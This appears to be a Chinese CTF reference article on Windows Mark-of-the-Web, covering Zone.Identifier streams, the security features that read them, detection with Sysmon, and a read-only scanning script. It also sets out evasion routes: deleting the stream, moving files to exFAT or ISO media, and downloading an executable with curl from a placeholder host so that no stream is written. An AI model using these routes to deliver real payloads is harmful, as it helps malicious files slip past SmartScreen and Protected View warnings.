---
title: "CTF Misc - MOTW 绕过与 Zone.Identifier 对抗"
categories: ["misc"]
topics:
  - "Zone.Identifier ADS 结构"
  - "ZoneId 取值与判定强度"
  - "SmartScreen 与 Office 受保护视图"
  - "CVE-2025-24061 解析层绕过"
  - "zip/ISO/网络共享传播差异"
  - "Sysmon 15 FileCreateStreamHash"
  - "Unblock-File 与策略面"
signals:
  - "Get-Item -Stream Zone.Identifier 返回 [ZoneTransfer] ZoneId=3"
  - "Sysmon 15 事件 TargetFilename 以 :Zone.Identifier 结尾"
  - "文件属性页常规标签出现 解除锁定 复选框"
  - "SmartScreen 弹窗 Windows 已保护你的电脑 且发布者为未知"
  - "Office 打开 xlsm 显示受保护的视图 黄色横幅且宏被禁用"
  - "wscript.exe 执行前弹出 打开文件 - 安全警告"
  - "zip 解压目录内文件全部缺少 Zone.Identifier 流"
  - "Zone.Identifier 的 HostUrl 指向非企业域或临时短链"
load_when: "落地文件被 SmartScreen、Office 受保护视图或 WSH 拦下、需要判断 MOTW 从哪来、能否消除或换载体时加载"
---

# CTF Misc - MOTW 绕过与 Zone.Identifier 对抗

> **适用版本**：Windows 10 22H2（19045）、Windows 11 23H2（22631）/24H2（26100）；NTFS/exFAT/FAT32/UDF；Office 2016–2024/365；Sysmon 15.x（含 15/26 号事件）；Defender 平台 4.18.x
> **最后更新**：2026-12-13
> **覆盖**：`Zone.Identifier` 的 ADS 结构与 `ZoneId` 语义、MOTW 的消费者与各自判据、各下载/解压/挂载通道的传播差异、CVE-2022-41091 与 CVE-2025-24061 的修复状态、Sysmon 15 与 SmartScreen 的检测面
> **参考**：ATT&CK T1553.005、MSRC 与 NVD 的 CVE-2025-24061 条目、`Unblock-File` 文档、Sysinternals Streams/Sysmon 文档

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

MOTW 不是一个"属性"，而是一条可删除、可伪造、可不存在的 NTFS 备用数据流（ADS）。判断要分成三层：流是否存在、`ZoneId` 是几、这个值由哪条通道写入。三层里任何一层判断错，后面的"绕过"都是空转。

| 观察点 | 含义 | 下一步 |
| --- | --- | --- |
| `Get-Item <f> -Stream Zone.Identifier` 有内容 | 文件带 MOTW | 读 `ZoneId`、`HostUrl`、`ReferrerUrl` 三条 |
| `dir /r` 输出里 `Zone.Identifier:$DATA` | 用原生命令确认流存在 | 与 `streams.exe` 交叉验证 |
| `ZoneId=3` | Internet 区，最严格档 | SmartScreen/受保护视图/WSH 警告都会触发 |
| `ZoneId=1` 或 `2` | Intranet/受信任站点 | 多数消费者不再提示，但仍受策略约束 |
| `ZoneId=0` | 本机区，等价"无标记" | 仍需确认流是否残留，部分解析器按存在性判断 |
| `ZoneId=4` | 受限站点区 | 直接拒绝打开，不要在这条路上折腾 |
| 文件属性页有"解除锁定"复选框 | 外壳识别到 MOTW（`HideZoneInfoOnProperties=0`） | 勾选/取消会改写或删除流，留痕在 Sysmon 26 |
| 卷为 FAT32/exFAT/UDF | 不支持 ADS，MOTW 无法存在 | `fsutil fsinfo volumeinfo <盘符>` 确认 |
| Sysmon 15 对该文件无记录 | 机器未开 `FileCreateStreamHash` 或规则未覆盖 `:Zone.Identifier` | `sysmon -c` 导配置后 grep 规则 |
| 下载目录内所有文件都没有流 | 走的是不写流的下载 API（curl/`Invoke-WebRequest`/`Expand-Archive`） | 关联 Sysmon 1 的下载命令行 |

补充判据：`Get-Item -Stream` 返回对象但内容为空（0 字节）时，说明流曾被创建又被截断。这种状态在不同 shell 版本下行为不一致——**必须实测**目标 build 上消费者是否仍拦截，不能按"空流等于无标记"推理。

## 核心知识点

### Zone.Identifier 的结构与 ZoneId 语义

流名固定为 `Zone.Identifier`（大小写不敏感），内容是 INI 文本，只有一个 `[ZoneTransfer]` 节：

```
[ZoneTransfer]
ZoneId=3
ReferrerUrl=https://example.invalid/download.html
HostUrl=https://example.invalid/pkg.zip
```

`ZoneId` 对应 URL Security Zones 的枚举：0 = 本地计算机、1 = 本地 Intranet、2 = 受信任站点、3 = Internet、4 = 受限站点。实践中 99% 的样本是 3；`HostUrl` 是"最终下载地址"，`ReferrerUrl` 是"来源页面"，取证时两者不一致（例如 `HostUrl` 指向已失效的短链）通常说明是二次转发。

写入方式只有三种：`IAttachmentExecute::Save`（浏览器、Outlook 用的就是它）、`IZoneIdentifier::Set`（外壳在复制/解压时调用）、以及手工写流。**`CopyFile` 这类 Win32 API 不复制 ADS**，所以"同一个文件复制一份"在不同工具下结果不同：Explorer 的复制/粘贴会传播，PowerShell 的 `Copy-Item` 不会。

### MOTW 的消费者与各自判据

不同的消费者读同一个流，但判据不同，所以"删了流还是被拦"经常发生：

| 消费者 | 读什么 | 触发表现 | 关掉/影响的策略 |
| --- | --- | --- | --- |
| SmartScreen（AppRep） | `ZoneId=3` + 文件信誉 | "Windows 已保护你的电脑"，需点"更多信息→仍要运行" | `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\SmartScreenEnabled` |
| Office 受保护视图 | 存在 MOTW 即进 PV | 黄色横幅、宏禁用、编辑需点"启用编辑" | `HKLM\SOFTWARE\Microsoft\Office\<ver>\Common\Security\ProtectedView` |
| Windows Script Host | MOTW → 安全警告 | "打开文件 - 安全警告"，选"运行"才执行 | `ZoneMap`/`SAFER` 相关策略 |
| ClickOnce（dfsvc） | 清单 MOTW + 签名 | 发布者提示，未签名直接拒 | 信任发布者证书 |
| msiexec | `.msi` 的 `ZoneId=3` | 未知发布者确认框 | `AlwaysInstallElevated`（不建议） |
| 外壳"解除锁定" | 流存在即显示复选框 | 用户一次点击即删流 | `HideZoneInfoOnProperties=1` 隐藏复选框 |
| 邮件附件（Outlook） | `SaveZoneInformation` 策略 | 附件落盘是否带流 | `SaveZoneInformation=2` 表示不保存区信息 |

最后一行是最容易被忽略的检测盲区：当 `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Attachments\SaveZoneInformation=2` 时，附件根本不写 MOTW，此时"绕过"与"没标记"在日志上无法区分。

### 传播通道差异：谁写流、谁不写

同一份字节，经过不同通道落到 NTFS 上，MOTW 结果完全不同。这张表是排查的核心依据，但**每行都要用 `Get-Item -Stream` 在目标 build 上复核**：

| 通道 | 是否写 MOTW | 机制 |
| --- | --- | --- |
| 浏览器下载（Edge/Chrome 保存） | 写，`ZoneId=3` | 走 `IAttachmentExecute::Save` |
| `bitsadmin` / `Start-BitsTransfer` | 写 | BITS 内部调用附件管理器 |
| `curl.exe` / `Invoke-WebRequest` | 不写 | 直接 `CreateFile` 写字节，不碰 ADS |
| Explorer 解压 zip | 写，继承 zip 的 `ZoneId` | 外壳解压走 `IFileOperation`，复制区信息 |
| 7-Zip 解压 | 取决于版本（21.07 之后默认传播） | 7-Zip 自行实现区信息复制 |
| `Expand-Archive`（PowerShell） | 不写 | .NET `ZipArchive` 不感知 ADS |
| `tar.exe`（bsdtar） | 不写 | 同上 |
| 从 SMB 共享直接运行 | 不写 | 远程文件无本地流；除非经 WebClient/WebDAV |
| Outlook 保存附件 | 写（受策略控制） | 附件管理器 |
| ISO/IMG 挂载后打开卷内文件 | 取决于 build 与容器标记 | 见下一节 |
| U 盘（exFAT/FAT32）中转 | 不写 | 文件系统无 ADS |

这里有两个"看起来像绕过、其实是语义空白"的点：`curl`/`Invoke-WebRequest` 根本不写流，`Expand-Archive` 不传播流。它们不依赖任何漏洞，因此在补丁之后依然成立，代价是流量侧特征（`curl` 的 UA、PowerShell 的 `Invoke-WebRequest` 命令行）比浏览器明显得多。

### 只读文件系统为什么让 MOTW 行为变复杂

ISO9660/UDF 是只读的，**无法承载 ADS**。所以当用户从"下载来的 ISO"里双击一个 exe 时，Shell 面对的是一个没有 `Zone.Identifier` 的文件，却又知道它来自 Internet。不同 build 给出的答案不同：

- Windows 10 21H2 及更早：不传播，卷内文件被视为本地文件（历史上的主要绕过点）。
- Windows 11 22H2 起：Shell 在打开挂载卷内文件时按容器的 MOTW 合成区信息，多数场景会拦。
- Windows 11 24H2：延续 22H2 的行为，且对"挂载来源"的判定更严（要求容器文件本身带 `ZoneId=3`）。

因此"ISO 能不能用"不是一个可以背下来的结论，而是一个必须在目标 build 上跑一次的判断。同理，VHD/VHDX 里的 NTFS 卷**可以**带 ADS（如果镜像制作时就写入了流），这是它与 ISO 的本质区别——判断依据是"卷内文件是否本来就带流"，而不是"容器类型"。

### 解析层绕过与两个 CVE 的现状

MOTW 的写入发生在"某个解析器处理某类文件"的代码路径里。当某条路径忘了调用 `IZoneIdentifier::Set`，就出现"从带标记容器里提取出的文件不带标记"的绕过，这类问题被归为"MOTW 安全特性绕过"：

- **CVE-2022-41091**：2022 年 11 月补丁日修复的 MOTW 绕过（Win11 22H2 → 22621.819，Win10 22H2 → 19045.2251）。修复方式是在对应解析路径补写区信息，**补丁后同一手法失效**。
- **CVE-2025-24061**：2025 年 3 月补丁日修复的 MOTW 绕过（Win11 24H2 → 26100.3476，Win10 22H2 → 19045.5608）。同样属于解析层遗漏，修复后不能再依赖该文件类型。

识别旧样本时，看到"某类文件从容器里出来却不带流"就应回查这两个 CVE 的修复状态，而不是当成"通用技巧"。当前仍成立的只有两类：一是文件系统本身不支持 ADS（UDF/exFAT/FAT32），二是调用方根本没走会写流的 API（curl/`Expand-Archive`）。

### 检测面：Sysmon 15 是唯一能直接看流的日志

- **Sysmon 15（FileCreateStreamHash）**：在命名流被创建时记录 `TargetFilename`（形如 `C:\Users\x\Downloads\a.zip:Zone.Identifier`）与 `Hash`（流内容的 SHA1/MD5/SHA256）。这是唯一能直接观测"谁给文件打了标记"的事件；注意它只记录**创建**，不记录删除。
- **Sysmon 11（FileCreate）**：记录文件本体落地，用来配对"文件先出现、流后出现"的时序。
- **Sysmon 1（ProcessCreate）**：下载器命令行（`curl.exe -o`、`Invoke-WebRequest`、`Expand-Archive`）决定了流会不会存在，这是最可靠的前置信号。
- **Sysmon 26（FileDeleteDetected）**：`Unblock-File` 或 `streams -d` 删除流后，文件修改时间变化可被 26 号捕获（部分版本对流删除记为文件修改而非删除）。
- **SmartScreen**：判定走 AppRep，事件落在 `Microsoft-Windows-SmartScreen/Debug`（默认禁用，`wevtutil sl Microsoft-Windows-SmartScreen/Debug /e:true` 打开），内容含 URL 与判定结果。
- **Defender**：1116/1117 记录扫描结果；ASR 规则"Block executable files from running unless they meet a prevalence, age, or trusted list criterion"对无信誉文件生效，与 MOTW 是两条独立判据。

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/算法层（`Zone.Identifier` 流的 INI 结构与 `ZoneId` 0–4 语义，属未文档化的事实标准）｜L2 实现/库层（附件管理器 `IAttachmentExecute::Save`、`IZoneIdentifier::Set`、Office 受保护视图、7-Zip 与 Sysmon 的流处理）｜L3 工具/环境层（Windows 10 19045 / 11 22631 / 26100 的 Shell 合成逻辑、NTFS 与 exFAT/UDF 的 ADS 能力、PowerShell 下载 API）｜L4 题型/出题层（正文"删流 / 换载体 / 换下载 API"三条路在 CTF 里还剩几条可走）。
- **L1｜`Zone.Identifier` 与 `ZoneId` 语义**：仍然成立。`[ZoneTransfer]` 单节加 `ZoneId`/`HostUrl`/`ReferrerUrl` 三键到 2026 年仍未被微软文档化为正式规范，但 Edge/Chrome/Outlook 依旧按此写入，正文"三层判断（流是否存在、`ZoneId` 是几、由哪条通道写入）"仍是唯一正确的顺序；判据不随 build 变化，变的只是消费者。
- **L2｜解析层绕过（CVE-2022-41091 与 CVE-2025-24061）**：已失效。前者在 2022-11 补丁日修复（Win11 22H2 → 22621.819、Win10 22H2 → 19045.2251），后者在 2025-03 修复（Win11 24H2 → 26100.3476、Win10 22H2 → 19045.5608），打过补丁的 build 上"从带标记容器里提取出的文件不带流"整条路断掉，只在识别 2022–2024 年旧样本时值得回查。
- **L2｜不走附件管理器的下载与解压 API**：仍然成立。`curl.exe`、`Invoke-WebRequest`、`Expand-Archive`（.NET `ZipArchive`）、`tar.exe` 都不调用 `IAttachmentExecute::Save`/`IZoneIdentifier::Set`，产物天然无流；这不是漏洞而是语义空白，2023–2026 的补丁不会改变它，代价是命令行与 UA 在 Sysmon 1 里比浏览器显眼得多。
- **L2｜7-Zip 的区信息传播**：条件可用。21.07（2021）之后默认复制区信息，更早版本不复制；用 `7z x` 解一个带 MOTW 的 zip 时产物带不带流取决于目标机装的版本，取证时不能按"解压即无流"断言，必须对每个产物跑 `Get-Item -Stream Zone.Identifier` 逐个复核。
- **L3｜ISO/IMG 只读卷的容器传播**：窗口收窄。ISO9660/UDF 承载不了 ADS，Win10 21H2 及更早不传播（历史上的主要绕过点），Win11 22H2 起 Shell 会按容器 MOTW 合成区信息，24H2（26100）还要求容器文件本身带 `ZoneId=3`；"ISO 能不能用"已从可背的结论退化为必须在目标 build 上跑一次的实验。
- **L3｜非 NTFS 卷（exFAT/FAT32/UDF）**：仍然成立但换了检测面。这些文件系统没有 ADS，MOTW 物理上无法存在，`Get-Item -Stream` 报"不支持"就是预期结果；绕过成立的同时检测重心从流转向介质接入与卷挂载事件，实际暴露面并不比删流小。
- **L3｜Sysmon 15 的 `FileCreateStreamHash`**：仍然成立。Sysmon 15.x（2024 起的 15 号事件线，含 26 号 `FileDeleteDetected`）在命名流被创建时记录 `TargetFilename` 与流内容哈希，是唯一能直接看"谁打了标记"的事件；它只记创建不记删除，删流只能靠 26 号或 `LastWriteTime` 差异倒推，且要求配置里显式包含该规则。
- **L3｜Office 受保护视图与 SmartScreen 的消费判据**：条件可用。Office 2016–2024/365 仍是"流存在即进 PV"，SmartScreen 走 AppRep 信誉（删流后照拦属正常现象），而 `SaveZoneInformation=2` 让附件根本不写流、把"绕过"与"未标记"在日志上抹成一样；判断前先读 `Attachments` 与 `ProtectedView` 两处策略再谈绕过。
- **L4｜题型迁移**：条件可用。2023 年后的 CTF 里 MOTW 更多作为取证与免杀评估题出现（给一组落地文件判断来源与消费者），而不是现场做一个绕过；正文 Step 1–Step 3 的判定流程仍是主线，变体表里第 3–9 条（换载体、换下载 API、非 NTFS 卷）才是当前真正可用的部分。
- **验证**：`Get-Item <file> -Stream *` 与 `cmd /c dir /r <file>` 交叉确认流存在，`Copy-Item` 一份到同卷临时目录确认副本无流（`Copy-Item` 不复制 ADS），再 `fsutil fsinfo volumeinfo <盘符>` 看文件系统是否支持 ADS；三步在任一 19045/22631/26100 机器上五分钟内可跑完。

## 攻击链与解题流程

### Step 1 确认流是否存在（三种手段交叉）
**目的**：避免把"没有流"误判成"流被消除"，也避免把"没有权限读"误判成"没有流"。
**命令**：

```powershell
$f = "C:\Users\public\Downloads\sample.exe"
Get-Item $f -Stream * -ErrorAction SilentlyContinue | Select-Object Stream,Length
Get-Item $f -Stream Zone.Identifier -ErrorAction SilentlyContinue | Get-Content
cmd /c dir /r "$f"
& "$env:USERPROFILE\Tools\streams.exe" -s $f 2>$null
```

**失败分支**：`Get-Item -Stream` 报"找不到"但 `dir /r` 显示 `:$DATA` → 权限不足读流（ACL 只给了读数据），用 `icacls` 看；两条都为空但属性页有"解除锁定" → 该文件在只读介质上，Shell 用合成方式判定，转 Step 5；`streams.exe` 报 `Access is denied` → 需要文件写权限，说明当前身份无法删流。

### Step 2 解析流内容并判定来源
**目的**：确认 `ZoneId` 等级与 URL 来源，决定后面走"删流"还是"换载体"。
**命令**：

```powershell
$f = "C:\Users\public\Downloads\sample.zip"
$z = Get-Content $f -Stream Zone.Identifier -ErrorAction Stop
$map = @{}
$z | Where-Object { $_ -match '^\s*\w+\s*=' } | ForEach-Object {
  $k,$v = $_ -split '=',2; $map[$k.Trim()] = $v.Trim()
}
$zone = [int]$map['ZoneId']
[pscustomobject]@{
  ZoneId = $zone
  Level  = @{0='Local';1='Intranet';2='Trusted';3='Internet';4='Restricted'}[$zone]
  Host   = $map['HostUrl']
  Refer  = $map['ReferrerUrl']
}
```

**失败分支**：`ZoneId` 解析失败（值非数字或缺失）→ 流被截断，按"存在但无效"处理，用十六进制看一眼 `Format-Hex`；`ZoneId=0` 但有 `HostUrl` → 被手工改写过，优先怀疑人为消除痕迹；`Get-Content` 抛"拒绝访问"→ 转 Step 1 的权限排查。

### Step 3 判定哪些消费者会在目标 build 上拦截
**目的**：把"有没有流"落到"会不会被拦"，这是唯一有意义的结论。
**命令**：

```powershell
$f = "C:\Users\public\Downloads\sample.xlsm"
# 复制一份到同卷临时目录做对照（Copy-Item 不复制 ADS，正好做对照样本）
$clean = "$env:TEMP\clean_copy.xlsm"; Copy-Item $f $clean -Force
Get-Item $clean -Stream Zone.Identifier -ErrorAction SilentlyContinue   # 预期为空
# 消费者一：Office 受保护视图策略
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Office\16.0\Common\Security\ProtectedView" -ErrorAction SilentlyContinue
# 消费者二：SmartScreen 开关
Get-ItemProperty "HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer" -Name SmartScreenEnabled -ErrorAction SilentlyContinue
# 消费者三：附件策略（决定是否连流都不写）
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Attachments" -ErrorAction SilentlyContinue
```

**失败分支**：`Copy-Item` 后发现副本**也**带流 → 该 PowerShell 版本或 `-Stream` 行为不同，改用 `[IO.File]::Copy` 对照；注册表项不存在 → 走默认策略（Office 默认对 Internet 文件开 PV），按默认值判断；`SmartScreenEnabled` 为 `Off` → 该用户/机器关掉了 SmartScreen，MOTW 只剩 Office 与 WSH 两个消费者。

### Step 4 选择对抗面并验证效果
**目的**：在"删流"、"换载体"、"换下载 API"三条路里选成本最低且不引入新检测面的一条。
**命令**：

```powershell
$f = "C:\Users\public\Downloads\sample.exe"
# 路线 A：删除流（需要文件写权限，动作本身留痕）
Unblock-File -Path $f
Get-Item $f -Stream Zone.Identifier -ErrorAction SilentlyContinue   # 应为空
# 路线 B：换载体——拷贝到一个无 ADS 的卷（示例：挂载的 UDF ISO 或 exFAT U 盘）
Get-Volume | Where-Object FileSystem -in 'exFAT','FAT32' | Select-Object DriveLetter,FileSystem
# 路线 C：用不写流的下载 API 重新取一次，对比两条流的差异
curl.exe -sSL -o "$env:TEMP\curl_copy.exe" "https://example.invalid/sample.exe"
Get-Item "$env:TEMP\curl_copy.exe" -Stream Zone.Identifier -ErrorAction SilentlyContinue
```

**失败分支**：`Unblock-File` 抛 `Access is denied` → 只读介质或 ACL 拒绝，走路线 B；exFAT 卷上 `Get-Item -Stream` 报"不支持"→ 说明该卷确实没有 ADS 能力，这本身就是要的结果；`curl` 下载的副本仍带流 → 有代理/网关在写流（企业 SSL 检查或 BITS 回退），改用 `Invoke-WebRequest -OutFile` 再对照一次。

### Step 5 检测对账：确认消痕动作比原标记更显眼
**目的**：多数"删流"动作在遥测里比"文件带 MOTW"更异常，需要先量化再决定。
**命令**：

```powershell
# 流创建（含 Zone.Identifier）
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; ID=15} -MaxEvents 50 |
  Where-Object { $_.Message -match 'Zone\.Identifier' } |
  Select-Object TimeCreated,@{n='Target';e={($_.Message -split "`n" | Select-String 'TargetFilename').Line}}
# 文件本体落地与下载器命令行
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; ID=1,11} -MaxEvents 80 |
  Where-Object { $_.Message -match 'curl|Invoke-WebRequest|Expand-Archive|Downloads' } |
  Select-Object TimeCreated,Id,@{n='Msg';e={($_.Message -split "`n")[0..1] -join ' | '}}
```

**失败分支**：15 号事件一条都没有 → 先确认 Sysmon 版本 ≥ 7.04 且配置里有 `FileCreateStreamHash` 规则（`sysmon -c <file>` 输出的 XML 里搜该标签）；有 15 号但全是浏览器写入、没有删除记录 → 删除动作需要 26 号或文件修改时间比对，加查 `LastWriteTime` 前后差异；`Get-WinEvent` 报服务未运行 → 目标没有 Sysmon，改用 Defender 的 1116 与文件时间线。

## 常见变体与绕过

1. **`Unblock-File` 删流** → 条件：文件写权限 → 差异是 PowerShell 命令行留在 4104 与 4688 里，比原标记显眼。
2. **`Remove-Item -Stream Zone.Identifier`** → 条件：同上 → 差异是 cmdlet 名称直接出现在脚本块日志。
3. **`streams.exe -d`** → 条件：需要 Sysinternals 落地 → 差异是工具本身带签名但来源可疑，且进程创建事件含 `-d` 参数。
4. **写入非 NTFS 卷（exFAT/FAT32 U 盘）** → 条件：物理介质或可写 exFAT 卷 → 差异是无流可删，检测面转到介质接入（`USB` 挂载事件）而非 ADS。
5. **ISO/IMG 挂载后从只读卷打开** → 条件：目标 build 未做容器传播（Win10 21H2 及更早）→ 差异是卷内无流，Shell 是否拦截取决于 build 合成逻辑，必须实测。
6. **VHD/VHDX 内 NTFS 卷** → 条件：挂载需要管理员或"磁盘管理"权限 → 差异是卷内文件可以预置/不预置流，完全由镜像制作者控制。
7. **`Expand-Archive` / `tar.exe` 解压** → 条件：zip 本身带 MOTW → 差异是解压产物无流，属语义空白而非漏洞，补丁后仍成立。
8. **`curl.exe` / `Invoke-WebRequest` 下载** → 条件：网络可达 → 差异是不走 `IAttachmentExecute`，但流量与命令行特征明显。
9. **SMB 共享直接执行** → 条件：可写共享 + 目标允许 `\\host\share\x.exe` 执行 → 差异是文件在服务器上，客户端不产生本地流。
10. **篡改 `ZoneId` 为 1/2** → 条件：有写权限 → 差异是部分消费者不再提示，但 `HostUrl` 与 `ZoneId` 语义矛盾本身就是检测特征。
11. **组策略关闭 MOTW（`SaveZoneInformation=2`）** → 条件：管理员 → 差异是全局降级，所有经附件管理器的下载都不带流，属于环境改造而非单次绕过。
12. **解析层绕过（CVE-2022-41091 / CVE-2025-24061 类）** → 条件：未打对应补丁 → 差异是零动作即可让产物无流；**已修复 build 上不要再用**，识别旧样本时才提。

## 工具与脚本模板

| 工具 | 用途 | 关键参数/位置 |
| --- | --- | --- |
| `streams.exe`（Sysinternals） | 列出/删除 ADS | `streams -s <dir>`、`streams -d <file>` |
| `dir /r`（cmd） | 原生命令看流 | `dir /r <file>` 输出 `:Zone.Identifier:$DATA` |
| `Get-Item -Stream` | PowerShell 读流 | `-Stream Zone.Identifier`，`-Stream *` 列全部 |
| `Unblock-File` | 删除区信息（等价解除锁定） | `Unblock-File -Path <file>` |
| `fsutil` | 看卷是否支持 ADS | `fsutil fsinfo volumeinfo C:` |
| `Mount-DiskImage` | 挂载 ISO/VHD 做载体实验 | `-ImagePath <iso> -PassThru` |
| `Get-Volume` | 列出卷与文件系统 | `Where-Object FileSystem -in 'exFAT','UDF'` |
| `Sysmon 15.x` | 15/11/26 事件取证 | `sysmon -c <config>`，需显式包含 `FileCreateStreamHash` |
| `wevtutil` | 打开 SmartScreen 调试通道 | `wevtutil sl Microsoft-Windows-SmartScreen/Debug /e:true` |
| `Process Monitor` | 追流的读写（`Detail` 含 `Zone.Identifier`） | Filter: `Path contains Zone.Identifier` |
| `7-Zip` | 对照"解压是否传播" | 版本 ≥ 21.07 默认传播 |
| `sigcheck` | 排除"签名/信誉"与 MOTW 的混淆 | `sigcheck -a -h <file>` |

可复制的批量扫描脚本（Python 3.8+，Windows，只读）：

```python
#!/usr/bin/env python3
"""扫描目录内每个文件的 Zone.Identifier 流并解析 ZoneId。
用法: python scan_motw.py C:\\Users\\public\\Downloads [--csv out.csv]
输出: 每条一行 "路径 | has_stream | ZoneId | HostUrl"
I/O: 只读打开 "<file>:Zone.Identifier"；--csv 时写 CSV，否则打印。
"""
import argparse
import csv
import os
import sys

STREAM = ":Zone.Identifier"
ZONES = {0: "Local", 1: "Intranet", 2: "Trusted", 3: "Internet", 4: "Restricted"}


def read_zone(path):
    """返回 (has_stream, zone_id, host_url)。无流返回 (False, None, '')。"""
    try:
        with open(path + STREAM, "r", encoding="utf-8", errors="replace") as fh:
            text = fh.read()
    except FileNotFoundError:
        return False, None, ""
    except OSError as exc:
        return None, f"error:{exc.errno}", ""
    fields = {}
    for line in text.splitlines():
        if "=" in line:
            key, _, val = line.partition("=")
            fields[key.strip().lower()] = val.strip()
    try:
        zone = int(fields.get("zoneid", ""))
    except ValueError:
        zone = None
    return True, zone, fields.get("hosturl", "")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("root")
    ap.add_argument("--csv")
    args = ap.parse_args()
    rows = []
    for dirpath, _dirs, files in os.walk(args.root):
        for name in files:
            path = os.path.join(dirpath, name)
            has, zone, host = read_zone(path)
            if has is None or (has and zone is None):
                continue
            if not has:
                continue
            rows.append({"path": path, "zone": zone, "level": ZONES.get(zone, "?"), "host": host})
    if args.csv:
        with open(args.csv, "w", newline="", encoding="utf-8-sig") as fh:
            writer = csv.DictWriter(fh, fieldnames=["path", "zone", "level", "host"])
            writer.writeheader()
            writer.writerows(rows)
    else:
        for r in rows:
            print(f"{r['path']} | ZoneId={r['zone']}({r['level']}) | {r['host']}")
    print(f"# total_with_motw={len(rows)}", file=sys.stderr)
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

判读要点：`zone` 为 `error:*` 说明流存在但读不了（ACL 或只读卷）；同一目录下 `has_stream=False` 的文件占比很高时，先怀疑下载通道而不是"有人删了流"；`host` 为空但 `ZoneId=3` 的样本，多半是手工构造的。

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| 在 FAT32/exFAT 上找 `Zone.Identifier` | 永远找不到，误判为"已被清除" | `fsutil fsinfo volumeinfo <盘符>` 看 `File System Name` |
| 用 `Copy-Item` 复制后仍期望带流 | 目标文件无流 | 对源和目标各跑一次 `Get-Item -Stream` |
| 删流后仍被 SmartScreen 拦 | 拦的是 AppRep 信誉，与 MOTW 无关 | 看提示是否为"未知发布者"；`sigcheck -a` 看签名 |
| 认为 `ZoneId=0` 等于无标记 | 部分解析器仍按"流存在"走提示 | `streams.exe -s` 确认流是否还在 |
| 在 ISO（只读卷）上写流 | `拒绝访问` | `Get-Volume -DriveLetter <x>` 看 `DriveType` 与只读属性 |
| Office 打开 xlsm 期望宏直接执行 | 受保护视图禁用宏 | 文件属性页看"解除锁定"，或 `Get-Item -Stream` |
| Sysmon 无 15 号事件就断定"没写过流" | 规则未覆盖 `:Zone.Identifier` | `sysmon -c <file>` 导出后搜 `FileCreateStreamHash` |
| 把 `Expand-Archive` 的结果当成"已生效的绕过" | 解压产物无流，但目标 build 的 Office 仍可能拦 | 在目标 build 上实际打开一次，看横幅 |
| 忽略 `SaveZoneInformation=2` | 全部下载都不带流，检测侧完全看不到 | `reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Attachments` |

## 进阶方向

1. **附件管理器的实现细节**：`IAttachmentExecute::Save` 的 `ATTACHMENT_PROMPT`/`ATTACHMENT_ACTION` 组合决定了"何时提示、何时写流"，读 Win32 文档中该接口的枚举语义能解释为什么某些下载器会写、某些不会。
2. **Shell 的区信息传播**：`IFileOperation` 的 `FOFX_PRESERVE_FILE_...` 标志与解压路径的关系，是理解"Explorer 解压传播、`Expand-Archive` 不传播"的根因；可在虚拟机里用 Procmon 观察 `SetFileInformation` 的 `FileBasicInformation`/ADS 写入。
3. **容器与卷的挂载栈**：`mountmgr` 与 `vhdmp`/`isostub` 的交互决定了"容器 MOTW 如何影响卷内文件"，读 Windows Internals 的存储章节比读博客更可靠。
4. **检测工程**：把 Sysmon 15（流创建）、11（文件落地）、1（下载器命令行）三路数据按 5 秒窗关联，量化"正常浏览器下载"与"手工 curl 下载"的区分度；核心难点是消除浏览器正常写流的噪声。
5. **跨平台对照**：macOS 的 `com.apple.quarantine` 与 Linux 的 xattr 都承担同类"来源标记"职责，比较三者的写入点与消费者，能得到"为什么这类机制总在解析层被绕过"的通用结论。

## 参考来源

- [ATT&CK T1553.005 Mark-of-the-Web Bypass](https://attack.mitre.org/techniques/T1553/005/) （访问于 2026-12-13）
- [MSRC 更新指南：CVE-2025-24061](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-24061) （访问于 2026-12-13）
- [NVD：CVE-2025-24061](https://nvd.nist.gov/vuln/detail/CVE-2025-24061) （访问于 2026-12-13）
- [NVD：CVE-2022-41091](https://nvd.nist.gov/vuln/detail/CVE-2022-41091) （访问于 2026-12-13）
- [Unblock-File 命令文档](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/unblock-file) （访问于 2026-12-13）
- [Sysinternals Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) （访问于 2026-12-13）
- [Sysinternals Streams](https://learn.microsoft.com/en-us/sysinternals/downloads/streams) （访问于 2026-12-13）
- [File Streams（Win32 备用数据流）](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams) （访问于 2026-12-13）
- [Attack Surface Reduction 规则参考](https://learn.microsoft.com/en-us/defender-endpoint/attack-surface-reduction-rules-reference) （访问于 2026-12-13）
